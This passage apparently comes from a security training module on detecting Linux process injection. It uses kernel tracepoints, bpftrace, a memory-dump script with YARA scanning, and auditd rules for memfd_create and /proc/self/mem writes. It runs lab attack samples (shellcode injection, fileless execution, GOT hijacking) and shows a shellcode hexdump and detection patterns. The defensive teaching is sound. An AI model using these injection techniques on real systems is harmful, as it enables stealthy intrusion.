| `__syscall_nr`         | `int`            | System call number corresponding to `write()`.                                                    |
| `fd`                   | `unsigned int`   | File descriptor passed to the syscall.                                                            |
| `buf`                  | `const char *`   | Pointer to the buffer containing data to be written.                                              |
| `count`                | `size_t`         | Number of bytes the syscall intends to write.                                                     |
| `print fmt`            | N/A              | Format string used by tracing tools to display `fd`, `buf`, and `count` in a human-readable form. |


A key advantage of tracepoints is that they provide the arguments of each system call, as shown above, which can later be used for pattern detection or monitoring. The same applies to the tracepoint for the `memfd_create` system call:

```shell
lab_adm@ubuntu:~/htb$ sudo cat /sys/kernel/debug/tracing/events/syscalls/sys_enter_memfd_create/format

name: sys_enter_memfd_create
ID: 618
format:
        field:unsigned short common_type;       offset:0;       size:2; signed:0;
        field:unsigned char common_flags;       offset:2;       size:1; signed:0;
        field:unsigned char common_preempt_count;       offset:3;       size:1; signed:0;
        field:int common_pid;   offset:4;       size:4; signed:1;

        field:int __syscall_nr; offset:8;       size:4; signed:1;
        field:const char * uname;       offset:16;      size:8; signed:0;
        field:unsigned int flags;       offset:24;      size:8; signed:0;

print fmt: "uname: 0x%08lx, flags: 0x%08lx", ((unsigned long)(REC->uname)), ((unsigned long)(REC->flags))
root@ubuntu:~# 
```

The `/sys/kernel/tracing/available_events` file lists all tracepoints that are present in the kernel. It shows the fully qualified names of each tracepoint in the `subsystem:event` format. In the following example, the output has been filtered to show only tracepoints that are related to `system call` tracing, effectively returning the fully qualified names of both the `sys_enter_*` and `sys_exit_*` tracepoints of each syscall-related tracepoint:

```shell
lab_adm@ubuntu:~/htb$ sudo cat /sys/kernel/tracing/available_events | grep syscalls

<SNIP>

raw_syscalls:sys_exit
raw_syscalls:sys_enter
syscalls:sys_exit_arch_prctl
syscalls:sys_enter_arch_prctl
syscalls:sys_exit_rt_sigreturn
syscalls:sys_enter_rt_sigreturn
syscalls:sys_exit_iopl
syscalls:sys_enter_iopl
syscalls:sys_exit_ioperm
syscalls:sys_enter_ioperm
syscalls:sys_exit_modify_ldt
syscalls:sys_enter_modify_ldt
syscalls:sys_exit_mmap
syscalls:sys_enter_mmap
syscalls:sys_exit_unshare
syscalls:sys_enter_unshare
syscalls:sys_exit_clone3
syscalls:sys_enter_clone3
syscalls:sys_exit_clone
syscalls:sys_enter_clone
syscalls:sys_exit_vfork
syscalls:sys_enter_vfork
syscalls:sys_exit_fork
syscalls:sys_enter_fork
syscalls:sys_exit_set_tid_address
syscalls:sys_enter_set_tid_address
syscalls:sys_exit_personality
syscalls:sys_enter_personality
syscalls:sys_exit_wait4

<SNIP>
```

The `bpftrace` command allows, among many other possibilities, attaching a small BPF program to a specific tracepoint, which triggers whenever the event source is solicited. In the following example, we want to instruct `bpftrace` to trace invocations of the `execve` system call and be notified at system call entry. First, we need to examine the data format returned by `execve`. The `filename` field provides, according to the `execve` system call documentation, the name of the executable to run.

```shell
lab_adm@ubuntu:~/htb$ sudo cat /sys/kernel/debug/tracing/events/syscalls/sys_enter_execve/format

name: sys_enter_execve
ID: 704
format:
        field:unsigned short common_type;       offset:0;       size:2; signed:0;
        field:unsigned char common_flags;       offset:2;       size:1; signed:0;
        field:unsigned char common_preempt_count;       offset:3;       size:1; signed:0;
        field:int common_pid;   offset:4;       size:4; signed:1;

        field:int __syscall_nr; offset:8;       size:4; signed:1;
        field:const char * filename;    offset:16;      size:8; signed:0;
        field:const char *const * argv; offset:24;      size:8; signed:0;
        field:const char *const * envp; offset:32;      size:8; signed:0;

print fmt: "filename: 0x%08lx, argv: 0x%08lx, envp: 0x%08lx", ((unsigned long)(REC->filename)), ((unsigned long)(REC->argv)), ((unsigned long)(REC->envp))
```

In `bpftrace`, the special variable `args` is automatically created when attaching to a tracepoint and maps to the tracepoint's event data layout, where each field defined in the `format` file becomes accessible as shown below. 

In the following example, we want to display the `execve` syscall ID contained in `__syscall_nr`, the PID of the process that invoked `execve`, which can be retrieved directly from the built-in `pid` variable in `bpftrace`, and the pathname of the executable being invoked, passed as an argument to `execve`:

```shell
lab_adm@ubuntu:~/htb$ sudo bpftrace -e 'tracepoint:syscalls:sys_enter_execve { printf("syscall_nr: %d, PID: %d, filename: %s\n", args->__syscall_nr, pid, str(args->filename)); }'

Attaching 1 probe...
syscall_nr: 59, PID: 95714, filename: /usr/sbin/sshd
syscall_nr: 59, PID: 95720, filename: /usr/bin/sleep
^[[Asyscall_nr: 59, PID: 95726, filename: /usr/sbin/sshd
syscall_nr: 59, PID: 95730, filename: /bin/sh
syscall_nr: 59, PID: 95731, filename: /opt/splunk/bin/python3.9
syscall_nr: 59, PID: 95732, filename: /sbin/ldconfig
syscall_nr: 59, PID: 95732, filename: /sbin/ldconfig.real
syscall_nr: 59, PID: 95733, filename: /opt/splunk/bin/splunk
syscall_nr: 59, PID: 95733, filename: /opt/splunk/bin/btool
syscall_nr: 59, PID: 95733, filename: /opt/splunk/bin/splunkd
syscall_nr: 59, PID: 95734, filename: /opt/splunk/bin/splunk
syscall_nr: 59, PID: 95734, filename: /opt/splunk/bin/btool
syscall_nr: 59, PID: 95734, filename: /opt/splunk/bin/splunkd
syscall_nr: 59, PID: 95737, filename: /bin/sh
syscall_nr: 59, PID: 95738, filename: /usr/bin/env
syscall_nr: 59, PID: 95738, filename: /usr/local/sbin/run-parts
syscall_nr: 59, PID: 95738, filename: /usr/local/bin/run-parts
syscall_nr: 59, PID: 95738, filename: /usr/sbin/run-parts
```

To access the potential arguments passed to a program launched with `execve`, we need to access the data in `argv`, the second argument of the system call. Thus in the following, command-line arguments of newly-created processes will be accessed through pointer arithmetic on `args->argv`, which is a pointer to an array of `char*` pointers. Since each pointer is 8 bytes on x64, adding `8`, `16`, or `24` to `args->argv` retrieves the addresses of `argv[1]`, `argv[2]`, and `argv[3]`. The `str()` helper is then used to read the string data from these memory addresses.

```shell
lab_adm@ubuntu:~/htb$ sudo bpftrace -e 'tracepoint:syscalls:sys_enter_execve { printf("filename: %s, argv[1]: %s, argv[2]: %s, argv[3]: %s\n", str(args->filename), str(*(args->argv + 8)), str(*(args->argv + 16)), str(*(args->argv + 24))); }'

Attaching 1 probe...
filename: /usr/bin/ping, argv[1]: localhost, argv[2]: -I, argv[3]: lo
filename: /bin/sh, argv[1]: -c, argv[2]: /opt/splunk/bin/python3.9 /opt/splunk/etc/apps/splunk_instrumen, argv[3]: 
filename: /opt/splunk/bin/python3.9, argv[1]: /opt/splunk/etc/apps/splunk_instrumentation/bin/instrumentation, argv[2]: --batch-num=8, argv[3]: 
filename: /bin/sh, argv[1]: -c, argv[2]: /opt/splunk/bin/python3.9 /opt/splunk/etc/apps/splunk_instrumen, argv[3]: 
filename: /opt/splunk/bin/python3.9, argv[1]: /opt/splunk/etc/apps/splunk_instrumentation/bin/instrumentation, argv[2]: --batch-num=2, argv[3]: 
filename: /bin/sh, argv[1]: -c, argv[2]: /opt/splunk/bin/python3.9 /opt/splunk/etc/apps/search/bin/quara, argv[3]: 
filename: /opt/splunk/bin/python3.9, argv[1]: /opt/splunk/etc/apps/search/bin/quarantine_files.py, argv[2]: , argv[3]: USER=root
```

An interesting thing to take into account is that we didn't set the value of the `enable` file to `1`, and it still holds `0`:

```shell
lab_adm@ubuntu:~/htb$ sudo cat /sys/kernel/debug/tracing/events/syscalls/sys_enter_execve/enable

0
```

This is because the BPF program directly attaches to the kernel tracepoint using the `tracepoint` infrastructure. Writing `1` to the `enable` control file allows events to be streamed to the `/sys/kernel/debug/tracing/trace_pipe` pipe file. Each of the `execve` syscall events is now streamed in real time and accessible via user-mode.

```shell
lab_adm@ubuntu:~/htb$  echo 1 | sudo tee /sys/kernel/debug/tracing/events/syscalls/sys_enter_execve/enable

lab_adm@ubuntu:~/htb$ sudo cat /sys/kernel/debug/tracing/trace_pipe

         splunkd-97298   [000] .N.. 65392.780962: sys_execve(filename: 7f91de67585d, argv: 7fff58473ab0, envp: 7fff58475720)
              sh-97299   [000] .N.. 65392.783564: sys_execve(filename: 559aba02ebd0, argv: 559aba02ec50, envp: 559aec02a858)
              sh-97313   [000] .N.. 65420.015170: sys_execve(filename: 56102fd95c50, argv: 56102fd95b98, envp: 56102fd95bb0)
            bash-97320   [000] .N.. 65428.651606: sys_execve(filename: 55644b3ab200, argv: 55644b2aedc0, envp: 55644b3adb50)
         splunkd-97323   [000] .N.. 65433.056046: sys_execve(filename: 7f91de67585d, argv: 7fff58473ab0, envp: 7fff58475720)
              sh-97324   [000] .N.. 65433.075948: sys_execve(filename: 55e0ebd5bc00, argv: 55e0ebd5bc98, envp: 55e0ebeb2858)
       python3.9-97327   [000] .N.. 65433.913314: sys_execve(filename: 7fd5a3b1c0e0, argv: 7fd5a3c93f10, envp: 7fd5a3b0a890)
        ldconfig-97327   [000] .N.. 65433.914763: sys_execve(filename: 55665e3b0b88, argv: 55665e3b0bd8, envp: 55665e3b0bf0)
```

---

## Using Yara Rules for Pattern Analysis

In the following section, we will craft a bash script to scan memory starting from a `runtime address` captured via kernel tracepoints. The executable `ScInject` (`/home/lab_adm/htb/tracepoints/ScInject`) decrypts a shellcode before executing it and also performs other actions, including invoking the `mremap` system call. `mremap` can resize or move an anonymous memory mapping that contains the shellcode, allowing the code to be consolidated or relocated without copying all pages. `ScInject` invokes `mremap` on the shellcode address.

To start, we enable the tracepoint that records entry into the `mremap` system call:

```shell
lab_adm@ubuntu:~/htb/challenges$ echo 1 | sudo tee /sys/kernel/debug/tracing/events/syscalls/sys_enter_mremap/enable
```

Then, we execute `ScInject`, and observe the produced output in `/sys/kernel/debug/tracing/trace_pipe`:

```shell
lab_adm@ubuntu:~/htb/challenges$ sudo cat /sys/kernel/debug/tracing/trace_pipe

ScInject-6983    [000] ....  2706.559328: sys_mremap(addr: 7f54a80b4000, old_len: 0, new_len: 4e, flags: 3, new_addr: 7)
ScInject-6994    [000] ....  2710.127161: sys_mremap(addr: 7fd5ba8e1000, old_len: 0, new_len: 4e, flags: 3, new_addr: 7)
```

![Terminal showing kernel trace_pipe logs with sys_mremap addr values 0x7f54a80b4000 and 0x7fd5ba8e1000 on the left, and the ScInject program printing ‘Shellcode allocated at’ the same two addresses on the right.](images/module-316-010.png)

The shellcode address is stored in "`addr`", allowing us to craft a bash script to retrieve two pieces of information: the memory address to which `mremap` was applied and the PID, which appears at the beginning of the trace output.

For each `mremap` invocation, the following script (`/home/lab_adm/htb/tracepoints/tracepoint_mem_dump.sh`) will dump the memory at the reported address for the corresponding PID by reading the process pseudo-file `/proc/<pid>/mem` and creating a dump file in `/tmp` using `dd`. Each dump filename will include the PID and the timestamp when the dump was taken, using the format `/tmp/<pid>_dump_HH_MM_SS.dmp`. 

In order to make the script modular and applicable to other syscalls that handle addresses, the `FIELD_TYPE` variable at the top of the script specifies which field or argument in each `/sys/kernel/debug/tracing/trace_pipe` entry contains the address to be dumped.

```bash
#!/bin/bash

FIELD_TYPE="${1:-addr}"

declare -A seen  # Associative array to track already seen addresses

echo "Extracting field: $FIELD_TYPE"

# Function to dump memory
dump_memory() {
    local pid=$1
    local address=$2
    local field_type=$3
    
    # Generate timestamp for filename
    timestamp=$(date +"%H_%M_%S")
    
    # Create dump filename
    dump_file="/tmp/${pid}_dump_${timestamp}.dmp"
    
    # Convert hex address to decimal for dd
    decimal_addr=$(printf "%d" $address)
    
    echo "Dumping 1024 bytes from PID $pid at address $address to $dump_file"
    
    # Use dd to dump memory from /proc/pid/mem
    if sudo dd if="/proc/$pid/mem" bs=1 count=1024 skip=$decimal_addr of="$dump_file" 2>/dev/null; then
        echo "Successfully dumped memory to $dump_file"
        
		# Display first few bytes as hexdump
        echo "First 32 bytes (hexdump):"
        hexdump -C "$dump_file" | head -2
    else
        echo "Failed to dump memory for PID $pid"
        # Clean up failed dump file
        rm -f "$dump_file"
    fi
    
    echo "---"
}

sudo cat /sys/kernel/debug/tracing/trace_pipe | while IFS= read -r line; do
    
	# Extract PID (number after first dash and before first space/bracket)
    if [[ "$line" =~ -([0-9]+) ]]; then
        pid="${BASH_REMATCH[1]}"
    else
        pid="unknown"
    fi

    # Check if the line contains the specified field type
    pattern="${FIELD_TYPE}:[[:space:]]*([0-9a-fA-F]+)"
    if [[ "$line" =~ $pattern ]]; then
        addr="${BASH_REMATCH[1]}"
        addr_lower="0x${addr,,}"  # Convert to lowercase

        # Check if the address hasn't been seen before
        if [[ -z "${seen[$addr_lower]}" ]]; then
            echo "PID: $pid - $FIELD_TYPE: $addr_lower"
            seen["$addr_lower"]=1  # Mark as seen
            
            # Only dump memory if we have a valid PID and address
            if [[ "$pid" != "unknown" ]]; then
                dump_memory "$pid" "$addr_lower" "$FIELD_TYPE"
            fi
        fi
    fi
done
```

In a first terminal, we run the script that will read and parse the trace file and produce a dump file for every address handled by the `mremap` syscall system-wide.

```shell
lab_adm@ubuntu:~/htb/tracepoints$ sudo ./tracepoint_mem_dump.sh
```

We have a small issue: an executable such as `ScInject` may run and exit very quickly, leaving our script without enough time to dump the memory region of interest from `/proc/<pid>/mem`. To prevent the process from releasing its memory before the dump completes, we can run `ScInject` under `gdb` in a second terminal, and set a breakpoint on the `exit` function (the libc exit) before resuming execution. The program will execute normally but `will stop before termination`, keeping its memory mappings intact so the dump can be performed.

```shell
lab_adm@ubuntu:~/htb/tracepoints$ gdb -q ./ScInject

Reading symbols from ./ScInject...
(No debugging symbols found in ./ScInject)

(gdb) break exit
Function "exit" not defined.
Make breakpoint pending on future shared library load? (y or [n]) y
Breakpoint 1 (exit) pending.

(gdb) r
Starting program: /home/lab_adm/htb/tracepoints/ScInject 
Shellcode allocated at: 0x7ffff7ffb000

Breakpoint 1, __GI_exit (status=1) at exit.c:138
138     exit.c: No such file or directory.
```

The `tracepoint_mem_dump.sh` script correctly detects `ScInject`'s `mremap` system call and produces a memory dump file at `/tmp/26089_dump_14_59_01.dmp`.

```shell
lab_adm@ubuntu:~/htb/tracepoints$ sudo ./tracepoint_mem_dump.sh

Extracting field: addr
PID: 26089 - addr: 0x7fb703644000
Dumping 1024 bytes from PID 26089 at address 0x7fb703644000 to /tmp/26089_dump_14_59_01.dmp
Successfully dumped memory to /tmp/26089_dump_14_59_01.dmp
First 32 bytes (hexdump):
00000000  31 db f7 e3 53 43 53 6a  02 89 e1 b0 66 cd 80 5b  |1...SCSj....f..[|
00000010  5e 52 68 02 00 11 5c 6a  10 51 50 89 e1 6a 66 58  |^Rh...\j.QP..jfX|
---
```

![Two terminal panes: left, gdb runs ScInject, sets a pending breakpoint on exit, prints ‘Shellcode allocated at: 0x7ffff7ffb000,’ then hits GI_exit; right, sudo tracepoint_mem_dump.sh dumps 1024 bytes from PID 3922 at 0x7ffff7ffb000 to /tmp/3922_dump_15_33_00.dmp and shows the first 32 bytes as a hex dump.](images/module-316-011.png)

```shell
lab_adm@ubuntu:~/htb/tracepoints$ ls /tmp/*.dmp

/tmp/26198_dump_15_00_03.dmp
```

The produced dump file can then be scanned with a YARA rule such as `Linux_Trojan_Metasploit.yar` to detect any msfvenom-generated executable code.

```shell
lab_adm@ubuntu:~/htb/tracepoints$ yara /home/lab_adm/protections-artifacts/yara/rules/Linux_Trojan_Metasploit.yar /tmp/3922_dump_15_33_00.dmp

Linux_Trojan_Metasploit_dd5fd075 /tmp/3922_dump_15_33_00.dmp
```

In the example above, the YARA rule that matched the pattern is `Linux_Trojan_Metasploit_dd5fd075`.


# Leveraging Auditd
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **hijack_got**: `/home/lab_adm/htb/hijack_got/hijack_got`
- **fileless_poc**: `/home/lab_adm/htb/fileless/fileless_poc`

---
## Linux Auditing System

The `Linux Audit System` is a comprehensive framework designed to monitor and log security-relevant activities on a Linux system, providing detailed tracking of multiple activity sources and giving administrators clear insight into system behavior. It uses kernel and user-space components to monitor system calls, file changes, and other critical events based on customizable rules. The Linux Audit System is composed of four main components:

- `Kernel component`: generates audit events whenever monitored system actions occur and passes them to user space through the [Netlink](https://en.wikipedia.org/wiki/Netlink) protocol.  
- `auditd daemon`: acts as the central collector, receiving audit events from the kernel, storing them in log files, and serving as the main hub for audit data.  
- `audisp dispatcher`: extends the functionality of `auditd` by relaying events in real-time to external consumers such as SELinux, remote logging systems, or custom applications.  
- `auditctl utility`: provides the control interface for configuring the kernel audit subsystem, including setting audit rules and adjusting parameters.  

The following diagram illustrates how these different components interact with one another:

![Linux Audit architecture. Kernel communicates via Netlink with auditd and auditctl. auditd writes to Logs and feeds audispd. audispd dispatches to plugins/apps (sealert/SELinux, Remote Logging, Custom App). Log analysis tools aulast, ausearch, and aureport read from Logs. Arrows show bidirectional flows where applicable.](images/module-316-012.png)

---
## Working with Auditd

The kernel generates audit events, while auditd receives, processes, and records them in log files (typically under `/var/log/audit/`). It tracks user activity, system calls, and file operations, producing a comprehensive audit trail that supports forensic investigations and intrusion detection.

Audit rules, defined in configuration files like `/etc/audit/audit.rules`, specify which events to monitor, such as file modifications or specific system calls. The audit daemon communicates with the kernel via the [Netlink](https://en.wikipedia.org/wiki/Netlink) protocol. 

The table below provides a detailed explanation of common parameters used in `Auditd` rules:

| Parameter | Description & Usage | Example & Notes |
| --- | --- | --- |
| `-a` | Appends a rule to an audit list. Format: `-a <action>,<list>`. Defines whether to always log (always) or never log (never) an event, and which list to use (exit, task, user, exclude). | `-a always,exit`. Use always for logging, never for suppression. Common lists include task for process creation and exit for syscall exit. |
| `-A` | Prepends a rule to a list. Same as `-a` but prioritizes rule order. Useful for high-priority rules. | `-A always,exit`. Less common than `-a` but ensures precedence. |
| `-S` | Specifies syscalls to monitor by name or number. Multiple syscalls can be listed with commas or repeated `-S`. | `-S execve -S openat`. Find syscall names with `ausyscall --dump`. Using -S all generates high overhead. |
| `-F` | Adds [filters to narrow scope](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/6/html/security_guide/app-audit_reference#sec-Audit_Event_Fields). Format: `-F <field>=<value>` or `-F <field>!=<value>`. Fields include arch, pid, uid, gid, path, exe. | `-F arch=b64 -F uid!=0`. Multiple -F combine with AND logic. Use != for exclusion. |
| `-p` | Defines file access permissions to monitor: r for read, w for write, x for execute, a for attribute change. | Often paired with -w. Example: `-w /etc/passwd -p wa`. |
| `-w` | Watches files or directories for access or modification. | `-w /etc/ld.so.preload -p wa`. Use for critical files such as /etc/passwd or /etc/ld.so.preload. Paths must be absolute. |
| `-k` | Assigns a key label to rules for log filtering. | `-k ld_preload_hijack`. Use descriptive keys. Maximum 31 characters, no spaces. |
| `-D` | Deletes all existing rules. Often used before loading new ones. | `-D`. Typically appears at the start of a rules file. |
| `-b` | Sets backlog buffer size in number of queued audit records. | `-b 8192`. Larger values reduce dropped events but consume more memory. |
| `-f` | Sets failure mode: 0 for silent, 1 for printk, 2 for panic. | `-f 1`. Use 2 on high-security systems to halt on failure. |
| `-e` | Enables, disables, or locks auditing. 0 disables, 1 enables, 2 locks rules. | `-e 2`. Locks configuration until reboot. |
| `-i` | Ignores case in string comparisons for paths or usernames. | `-i -F path=/ETC/PASSWD`. Useful for case-insensitive matches. |
| `-c` | Continues processing rules after a match. | `-c`. Default behavior is to stop after the first match unless specified. |

Auditd also provides commands that allow interaction with the daemon for configuration, log retrieval, and aggregation. The four main `auditd` commands we will need are the following:

- `auditctl`: Add, delete, or modify audit rules in real-time; control what events are being monitored by the audit daemon.
- `aureport`: Create summaries and reports from audit logs, such as login attempts, file accesses, or system calls.
- `ausearch`: Search and filter audit logs based on criteria like time, user, process, or event type.
- `augenrules`: Compile and load persistent audit rules from `/etc/audit/rules.d/` so they are applied automatically at boot time.

The `auditd` daemon is highly prized by monitoring tools and SIEM systems for its real-time, tamper-resistant, and granular logging of user actions, system calls, and file accesses. Its customizable rules enable precise event tracking, making it indispensable for intrusion detection and forensic analysis in Linux environments.

In this section, we will focus on how `auditd` can support the detection of process injection techniques.  

---
## Setting Watch Points on Sensitive System Calls

Auditd provides tracing and logging capabilities for system calls. In the following example, we want to set up a rule to detect calls to the `memfd_create` system call, which is a notable IOC for detecting fileless execution techniques. To do so, we simply instruct `auditd` to add a rule stating that the `memfd_create` system call should always be monitored. 

```shell
root@ubuntu:~# auditctl -a always,exit -F arch=b64 -S memfd_create -k memfd_monitor
```

`-a always,exit` specifies that we always want to log when the `memfd_create` system call exits. `-F arch=b64` restricts logging to 64-bit syscalls. `-S memfd_create` defines the system call to monitor, and `-k memfd_monitor` tags the log entries with the key `memfd_monitor` for easier filtering later.

With the `-l` option of `auditctl`, we can see that the rule is now properly registered by auditd:

```shell
root@ubuntu:~# auditctl -l

-a always,exit -F arch=b64 -S memfd_create -F key=memfd_monitor
```

We must note that this rule is not permanent, and if the audit daemon restarts, it will be lost. To make rules persistent, they can be added directly under the `/etc/audit/rules.d/` directory. This way, after the daemon restarts, the rules become active again.

```shell
root@ubuntu:~# echo "-a always,exit -F arch=b64 -S memfd_create -F key=memfd_monitor" > /etc/audit/rules.d/99-memfd_create.rules
root@ubuntu:~# systemctl restart auditd
root@ubuntu:~# auditctl -l

-a always,exit -F arch=b64 -S memfd_create -F key=memfd_monitor
```

Now, we execute the `fileless_poc` program we examined earlier. Here, we spawn a `/bin/bash` process reflectively, i.e., from memory.

```shell
lab_adm@ubuntu:~/htb/fileless$ ./fileless_poc /bin/bash

Writing 1183448 bytes to fd 3
Buffer address: 0x7f319e46b010
```

We can immediately observe in the `/var/log/audit/audit.log` file that an entry corresponds to the `memfd_create` system call triggered by `fileless_poc`:

```shell
lab_adm@ubuntu:~/htb/fileless$ grep 'memfd_monitor' /var/log/audit/audit.log

type=SYSCALL msg=audit(1758372194.058:3704931): arch=c000003e syscall=319 success=yes exit=3 a0=55f9e92b701c a1=1 a2=7f9e330c71f2 a3=0 items=0 ppid=639023 pid=639089 auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 egid=1000 sgid=1000 fsgid=1000 tty=pts5 ses=315 comm="fileless_poc" exe="/home/lab_adm/htb/fileless/fileless_poc" key="memfd_monitor"ARCH=x86_64 SYSCALL=memfd_create AUID="lab_adm" UID="lab_adm" GID="lab_adm" EUID="lab_adm" SUID="lab_adm" FSUID="lab_adm" EGID="lab_adm" SGID="lab_adm" FSGID="lab_adm"
```

Below is a table explaining the meaning of some of the relevant fields in this log entry:


| Member      | Value                             | Explanation                                                                 |
|-------------|-----------------------------------|-----------------------------------------------------------------------------|
| `type`        | SYSCALL                           | Type of audit event; here, a system call was captured.                       |
| `msg`         | audit(1758372194.058:3704931)     | Audit message with timestamp (Unix epoch) and `event ID` for tracking.       |
| `syscall`     | 319                               | System call number; [319 is `memfd_create`](https://filippo.io/linux-syscall-table/#:~:text=319,memfd_create), creating a fileless memory file.  |
| `success`     | yes                               | Indicates if the syscall succeeded (yes/no).                                 |
| `exit`        | 3                                 | Exit code or return value of the syscall; 3 is the file descriptor.          |
| `a0`          | 55f9e92b701c                     | First argument of the syscall (e.g., memory address or pointer).              |
| `a1`          | 1                                 | Second argument of the syscall (e.g., flags for [`memfd_create`](https://man7.org/linux/man-pages/man2/memfd_create.2.html)).             |
| `a2`          | 7f9e330c71f2                     | Third argument of the syscall (e.g., another parameter).                      |
| `a3`          | 0                                 | Fourth argument of the syscall (often unused or 0).                          |
| `ppid`        | 639023                            | Parent Process ID; identifies the parent process of the one making the call. |
| `pid`         | 639089                            | Process ID; identifies the process executing the syscall.                    |
| `auid`, `uid`, `gid`, `euid`, `suid`, `fsuid`, `egid`, `sgid`, `fsgid` | 1000 (lab_adm) | User and group IDs (all lab_adm, 1000) identifying the original user, effective user/group, setuid/setgid, and filesystem user/group for the session, process, and syscall permissions. |
| `comm`        | fileless_poc                      | Command name; the name of the program or command executed.                   |
| `exe`         | /home/lab_adm/htb/fileless/fileless_poc | Full path of the executable file that triggered the event.             |
| `ARCH`        | x86_64                            | Human-readable architecture; confirms x86_64 platform.                       |

We can also use `ausearch` with the `-k` option to filter audit logs by the `memfd_monitor` key.

```shell
lab_adm@ubuntu:~$ sudo ausearch -k memfd_monitor

----
time->Sat Sep 20 12:43:14 2025
type=PROCTITLE msg=audit(1758372194.058:3704931): proctitle=2F686F6D652F6C61625F61646D2F6874622F66696C656C6573732F66696C656C6573735F706F63002F62696E2F62617368
type=SYSCALL msg=audit(1758372194.058:3704931): arch=c000003e syscall=319 success=yes exit=3 a0=55f9e92b701c a1=1 a2=7f9e330c71f2 a3=0 items=0 ppid=639023 pid=639089 auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 egid=1000 sgid=1000 fsgid=1000 tty=pts5 ses=315 comm="fileless_poc" exe="/home/lab_adm/htb/fileless/fileless_poc" key="memfd_monitor"
```

In Splunk, `auditd` logs are ingested as structured events where each line from `/var/log/audit/audit.log` becomes a `single event`. Splunk parses the log into fields using key-value pairs present in the log (`key=value`) and the built-in `linux_audit` sourcetype that was previously configured, allowing automatic extraction of all the event's metadata. Timestamps are normalized from the `msg=audit(...)` field for event ordering, while host and source information are added based on the system and file path. This structured ingestion enables efficient searching, filtering, and correlation of syscall events without additional parsing.

![Splunk search for ‘syscall=319 AUID=lab_adm’ in last 24 hours showing 2 linux_audit events from /var/log/audit/audit.log on host ubuntu; both SYSLOG entries indicate memfd_create (syscall 319) by user lab_adm running fileless_poc, with success=yes and audit timestamps around 9/20/25 12:43.](images/module-316-013.png)

--- 
## Detecting Write Accesses to /proc/self/mem

In some of the examples we examined earlier, we showed how writing to `/proc/self/mem` can bypass assigned memory protections and allows us to write into a region even when that region is `not writable`. As a result, the program does not need to change protections with a call like `mprotect` and can even modify the content of regions that were mapped by the kernel, such as the [vDSO](https://man7.org/linux/man-pages/man7/vdso.7.html).

The `auditd` system can track file changes under `/proc` and report modifications to `/proc/self/mem` because `/proc` is a virtual filesystem where file accesses can be monitored. `/proc/self/mem` is indirectly covered by a watch on `/proc`. Setting a direct watch on `/proc/self/mem` will fail because it is a special, process-specific file representing the memory of the current process, dynamically resolved at access time, making it an invalid target for `auditd` rules. The kernel’s audit subsystem does not support direct watches on such pseudo-files due to their transient and process-specific nature, so broader monitoring of the `/proc` directory is required. Audit tracks all system calls interacting with procfs, so any system call accessing `/proc/self/mem` will be reported. To achieve this, a permanent rule can be added to `auditd` to monitor write access to all items under `/proc`, using the key `watch_proc`.

```shell
root@ubuntu:~# echo "-w /proc -p w -F uid!=0 -k watch_proc" > /etc/audit/rules.d/99-proc.rules
root@ubuntu:~# systemctl restart auditd
root@ubuntu:~# auditctl -l

-a always,exit -F arch=b64 -S memfd_create -F key=memfd_monitor
-a always,exit -S all -F dir=/proc -F perm=w -F uid!=0 -F key=watch_proc
```

We also added a specific condition: `-F uid!=0`. Since the `/proc` virtual filesystem is heavily accessed, we specified in the rule that logs should only be generated for write access by non-root processes. This will drastically reduce the volume of logs because a regular user can access far fewer files in `procfs` than the root user.

```shell
lab_adm@ubuntu:~$ find /proc -maxdepth 1 -user root -perm /u=rw | wc -l

293
```

```shell
lab_adm@ubuntu:~$ find /proc -maxdepth 1 -user lab_adm -perm /u=rw | wc -l

11
```

Once the rule is set up, we can then run one of the artifacts we examined earlier, which enabled us to perform code injection by writing directly into the local process memory via `/proc/self/mem`. Here, we choose to perform GOT hijacking:

```shell
lab_adm@ubuntu:~$ /home/lab_adm/htb/got_hijack/hijack_got 

.got/plts found: GOT=0x55a67e8f2e08 PLT=0x55a67e8ef020 PLT.SEC=0
jmpq at 0x55a67e8ef026 -> GOT slot 0x55a67e8f2e18 -> target 0x0
jmpq at 0x55a67e8ef030 -> GOT slot 0x55a67e8f2e20 -> target 0x7f7d109ab400 (__errno_location)
jmpq at 0x55a67e8ef040 -> GOT slot 0x55a67e8f2e28 -> target 0x7f7d10ca3350 (_ZNSt13basic_filebufIcSt11char_traitsIcEE5closeEv)
jmpq at 0x55a67e8ef050 -> GOT slot 0x55a67e8f2e30 -> target 0x7f7d10ca56b0 (_ZNSt14basic_ifstreamIcSt11char_traitsIcEED1Ev)
jmpq at 0x55a67e8ef060 -> GOT slot 0x55a67e8f2e38 -> target 0x7f7d10cd96b0 (_ZNKSt7__cxx1112basic_stringIcSt11char_traitsIcESaIcEE7compareEPKc)
jmpq at 0x55a67e8ef070 -> GOT slot 0x55a67e8f2e40 -> target 0x7f7d10c695c0 (_ZNSt8ios_baseC1Ev)

<SNIP>

[*] patching GOT slot 0x55a67e8f2f58 -> 0x55a67e8f0980
[+] patched

<SNIP>
```

Let's now examine what has been generated for our `watch_proc` log key.

```shell
root@ubuntu:~# ausearch -k watch_proc

----
time->Sat Sep 20 22:08:24 2025
type=PROCTITLE msg=audit(1758406104.443:3705522): proctitle="/home/lab_adm/htb/got_hijack/hijack_got"
type=PATH msg=audit(1758406104.443:3705522): item=0 name="/proc/self/mem" inode=6041460 dev=00:05 mode=0100600 ouid=1000 ogid=1000 rdev=00:00 nametype=NORMAL cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0
type=CWD msg=audit(1758406104.443:3705522): cwd="/home/lab_adm/htb"
type=SYSCALL msg=audit(1758406104.443:3705522): arch=c000003e syscall=257 per=400000 success=yes exit=3 a0=ffffff9c a1=55e6db088009 a2=2 a3=0 items=1 ppid=678144 pid=693504 auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 egid=1000 sgid=1000 fsgid=1000 tty=pts1 ses=324 comm="hijack_got" exe="/home/lab_adm/htb/got_hijack/hijack_got" key="watch_proc"
```

